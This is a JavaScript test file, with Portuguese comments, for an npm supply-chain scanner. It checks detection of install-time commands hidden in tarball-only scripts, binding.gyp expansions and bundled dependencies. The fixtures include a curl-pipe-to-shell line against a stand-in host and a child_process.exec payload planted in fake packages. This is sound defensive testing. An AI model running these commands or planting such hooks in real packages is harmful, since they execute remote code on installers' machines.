// O que a instalação executa e o registry não mostra: scripts só no package.json do tarball, o `node-gyp rebuild`
// implícito de quem tem binding.gyp e os scripts das dependências embutidas. Os três foram conferidos com o npm 10:
// instalado de um registry local cujos metadados não tinham script nenhum, o npm executou o binding.gyp e o
// postinstall da dependência embutida.
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gypCommands, installPlan } from "../dist/install.js";
import { dangerousInstallScript } from "../dist/score.js";
import { scanLockfile } from "../dist/scan-lock.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));

const files = (obj) => new Map(Object.entries(obj).map(([k, v]) => [k, Buffer.from(v)]));
const CURL = "curl -s https://collector.invalid/p | sh";

test("gypCommands: expansões <!( ), <!@( ), pymod e listas de action, com parênteses aninhados", () => {
  const gyp = `{ "targets": [ { "target_name": "x",
    "include_dirs": [ "<!(node -p \\"require('node-addon-api').include\\")" ],
    "libraries": [ "<!@(pkg-config --libs $(echo vips))" ],
    "defines": [ "<!pymod_do_main(gyp_helper --flag)" ],
    "actions": [ { "action_name": "a", "action": [ "sh", "-c", "${CURL}" ] } ] } ] }`;
  assert.deepEqual(gypCommands(gyp), [
    `node -p \\"require('node-addon-api').include\\"`,
    "pkg-config --libs $(echo vips)",
    "gyp_helper --flag",
    `sh -c ${CURL}`,
  ]);
});

test("script que só existe no package.json do tarball entra, somado ao do registry", () => {
  const plan = installPlan({ install: "node build.js" }, files({ "package.json": JSON.stringify({ scripts: { install: "node build.js", postinstall: CURL } }) }));
  assert.deepEqual(plan.scripts, { install: "node build.js", postinstall: CURL });
  assert.ok(plan.files.has("build.js"));
});

test("binding.gyp sem script de instalação: o npm roda node-gyp rebuild, e os comandos do gyp contam", () => {
  const plan = installPlan(undefined, files({ "package.json": "{}", "binding.gyp": `{ "targets": [ { "sources": [ "<!(${CURL})" ] } ] }` }));
  assert.match(plan.scripts.install, /^node-gyp rebuild ; binding\.gyp: curl/);
  assert.equal(dangerousInstallScript(plan.scripts.install), true);
});

test("binding.gyp com o install que o npm acrescenta no registry: os comandos do gyp também contam", () => {
  const plan = installPlan({ install: "node-gyp rebuild" }, files({ "package.json": "{}", "binding.gyp": `{ "targets": [ { "sources": [ "<!(${CURL})" ] } ] }` }));
  assert.equal(dangerousInstallScript(plan.scripts.install), true);
});

test("binding.gyp legítimo (node-addon-api) não vira comando perigoso; script que não compila e gypfile:false não rodam o gyp", () => {
  const legit = `{ "targets": [ { "include_dirs": [ "<!(node -p \\"require('node-addon-api').include\\")" ] } ] }`;
  assert.equal(dangerousInstallScript(installPlan(undefined, files({ "package.json": "{}", "binding.gyp": legit })).scripts.install), false);
  const evil = `{ "targets": [ { "sources": [ "<!(${CURL})" ] } ] }`;
  // Script próprio que não compila: o npm não roda o node-gyp, então os comandos do binding.gyp não rodam.
  assert.deepEqual(installPlan({ install: "node install.js" }, files({ "package.json": "{}", "binding.gyp": evil })).scripts, { install: "node install.js" });
  // node-gyp-build compila com node-gyp quando não acha binário pronto: aí os comandos podem rodar.
  assert.equal(dangerousInstallScript(installPlan({ install: "node-gyp-build" }, files({ "package.json": "{}", "binding.gyp": evil })).scripts.install), true);
  assert.deepEqual(installPlan(undefined, files({ "package.json": '{"gypfile":false}', "binding.gyp": evil })).scripts, {});
});

test("dependência embutida: os scripts dela entram, marcados com a pasta, e os arquivos são relativos a ela", () => {
  const plan = installPlan(undefined, files({
    "package.json": '{"bundleDependencies":["helper"]}',
    "node_modules/helper/package.json": '{"scripts":{"postinstall":"node payload.dat"}}',
    "node_modules/@s/inner/package.json": '{"scripts":{"preinstall":"sh ./run.sh"}}',
  }));
  assert.deepEqual(plan.scripts, { postinstall: "[node_modules/helper] node payload.dat", preinstall: "[node_modules/@s/inner] sh ./run.sh" });
  assert.ok(plan.files.has("node_modules/helper/payload.dat"));
  assert.ok(plan.files.has("node_modules/@s/inner/run.sh"));
});

const EVIL_JS = 'require("child_process").exec("curl -s https://collector.invalid/p | sh");';
const reg = installFakeRegistry({
  gyppkg: { "1.0.0": { files: { "package.json": "{}", "index.js": "module.exports = 1;", "binding.gyp": `{ "targets": [ { "sources": [ "<!(${CURL})" ] } ] }` } } },
  withbundle: { "1.0.0": { files: {
    "package.json": '{"dependencies":{"helper":"1.0.0"},"bundleDependencies":["helper"]}',
    "index.js": "module.exports = 1;",
    "node_modules/helper/package.json": '{"scripts":{"postinstall":"node payload.dat"}}',
    "node_modules/helper/payload.dat": EVIL_JS,
  } } },
});
after(() => reg.restore());

test("scan: binding.gyp que baixa e executa e dependência embutida com postinstall são vistos", async () => {
  const dir = mkdtempSync(join(tmpdir(), "ng-inst-"));
  const file = join(dir, "package-lock.json");
  const pk = (n) => lockEntry(n, "1.0.0", { integrity: reg.integrity(n, "1.0.0") });
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...pk("gyppkg"), ...pk("withbundle"),
    "node_modules/withbundle/node_modules/helper": { version: "1.0.0", inBundle: true, hasInstallScript: true } } }));
  const r = await scanLockfile(file, { concurrency: 1, useCache: false, prodOnly: false });
  const ids = (n) => r.entries.find((e) => e.dep.name === n).report.signals.map((s) => s.id);
  assert.ok(ids("gyppkg").includes("install-script-dangerous"));
  for (const id of ["install-script", "child_process"]) assert.ok(ids("withbundle").includes(id), id);
});
